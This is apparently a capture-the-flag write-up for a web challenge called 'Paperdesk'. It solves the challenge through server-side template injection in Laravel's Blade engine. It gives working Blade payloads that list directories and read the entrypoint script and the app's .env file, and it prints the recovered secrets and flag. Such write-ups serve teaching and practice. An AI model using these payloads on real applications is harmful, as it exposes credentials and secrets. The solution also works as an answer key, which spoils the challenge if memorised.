# Paperdesk

Web, hard, 500 pts, SSTI.

Flag: `rectf26{7a5709ea6fea0905b76f6c63a9d6c31f}`

## What it is

A handbook viewer where you author "display markup" that the server compiles with its templating engine and renders back. That's a template injection setup because if my input lands in the template source I get code execution. The goal is to read the platform secret in the app's env file, which sits one dir above the document root.

## Figuring out the engine

I guessed Jinja2 at first since the other paperdesk stuff was python but this one's actually Laravel so the engine is Blade (PHP). The server header and the whole "upstream product" framing pointed at Laravel.

Why Blade matters, `{{ ... }}` in Blade echoes a PHP expression (and HTML-escapes the output) and `@php ... @endphp` runs raw PHP. So the "markup" is just arbitrary PHP. `{{ 7*7 }}` gave `49` which confirmed it.

Accounts are self-service:

```
POST /api/register
{"name":"tester","email":"tester@example.com","password":"password123","password_confirmation":"password123"}
-> {"api_token":"..."}
```

Then you submit markup for your device, which is where the injection goes.

## Finding the flag

Blade calls PHP functions directly so I listed around the filesystem:

```blade
{{ implode(', ', scandir('/')) }}
{{ base_path() }}
{{ implode(', ', scandir('/app')) }}
```

At `/` there was `flag-entrypoint.sh` which is the script that drops the flag into the container, so I read that one first to see where the flag actually ends up.

One gotcha, `{{ }}` HTML-escapes the output so when I read the script it came back full of `&quot;` and `&gt;`. Use `{!! !!}` for the raw bytes instead:

```blade
{!! file_get_contents('/flag-entrypoint.sh') !!}
```

The script does `preg_replace` on `/app/.env` to set `PLATFORM_SECRET=<flag>` and then unsets the `FLAG` env var afterwards. So dumping `getenv()` at runtime wouldn't show anything since the flag only lives in the .env file now. That's deliberate because it forces you to read the file, which matches the description ("in the application's environment file").

## Reading the env

```blade
{!! file_get_contents('/app/.env') !!}
```

```env
APP_NAME=paperdesk
APP_ENV=production
APP_KEY=base64:Zm9ybXMtaXMtbm90LWEtc2VjcmV0LXN0b3JlLXJlYWxseQ==
DB_DSN=sqlite:/var/lib/paperdesk/paperdesk.sqlite
PLATFORM_SECRET=rectf26{7a5709ea6fea0905b76f6c63a9d6c31f}
```

(the APP_KEY base64 decodes to "forms-is-not-a-secret-store-really", just flavour and not the flag.)

Flag: `rectf26{7a5709ea6fea0905b76f6c63a9d6c31f}`

## Notes

"compiled by the templating engine" = SSTI and fingerprint the engine before firing payloads since I almost threw Jinja2 payloads at a PHP app. Reading the entrypoint script first saved me from a dead-end env dump because it told me the flag had been moved into the file.
